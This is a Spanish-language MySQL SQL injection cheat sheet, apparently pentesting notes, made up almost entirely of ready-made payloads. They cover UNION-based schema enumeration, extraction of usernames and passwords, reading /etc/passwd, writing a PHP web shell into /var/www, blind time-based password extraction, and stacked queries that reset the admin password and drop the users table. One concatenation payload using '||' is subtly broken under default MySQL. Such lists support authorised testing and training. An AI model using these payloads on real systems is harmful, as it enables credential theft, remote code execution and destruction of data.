tags:
  - sqli
  - mysql
  - database
  - injection

# MySQL SQL Injection

## Detección

| Comilla simple | `'` |
| Sleep | `' AND SLEEP(5)-- -` |
| OR verdadero | `' OR 1=1-- -` |
| Error | `' AND EXTRACTVALUE(1,CONCAT(0x7e,@@version))-- -` |

## Versión y motor

| Versión | `' UNION SELECT @@version,2,3-- -` |
| Usuario | `' UNION SELECT USER(),2,3-- -` |
| DB actual | `' UNION SELECT DATABASE(),2,3-- -` |
| @@hostname | `' UNION SELECT @@hostname,2,3-- -` |

## Enumeración

| DBs | `' UNION SELECT schema_name,2,3 FROM information_schema.schemata-- -` |
| Tablas | `' UNION SELECT table_name,2,3 FROM information_schema.tables WHERE table_schema='db'-- -` |
| Columnas | `' UNION SELECT column_name,2,3 FROM information_schema.columns WHERE table_name='users'-- -` |
| GROUP_CONCAT | `' UNION SELECT GROUP_CONCAT(table_name),2,3 FROM information_schema.tables WHERE table_schema='db'-- -` |

## Extracción de datos

| Básico | `' UNION SELECT username,password,3 FROM users-- -` |
| GROUP_CONCAT | `' UNION SELECT GROUP_CONCAT(username||':'||password),2,3 FROM users-- -` |

## Lectura / Escritura archivos

| LOAD_FILE | `' UNION SELECT LOAD_FILE('/etc/passwd'),2,3-- -` |
| INTO OUTFILE | `' UNION SELECT '',2,3 INTO OUTFILE '/var/www/shell.php' FIELDS TERMINATED BY '<?php system($_GET[1]); ?>'-- -` |

## Blind

| Boolean | `' AND SUBSTRING(version(),1,1)='5'-- -` |
| Time-based | `' AND IF(SUBSTRING(version(),1,1)='5',SLEEP(5),0)-- -` |
| Extraer char | `' AND IF(SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a',SLEEP(5),0)-- -` |

## Stacked Queries

| INSERT | `'; INSERT INTO users(username,password) VALUES('hack','hack');-- -` |
| UPDATE | `'; UPDATE users SET password='pwned' WHERE username='admin';-- -` |
| DELETE | `'; DELETE FROM users WHERE username='test';-- -` |
| DROP | `'; DROP TABLE users;-- -` |
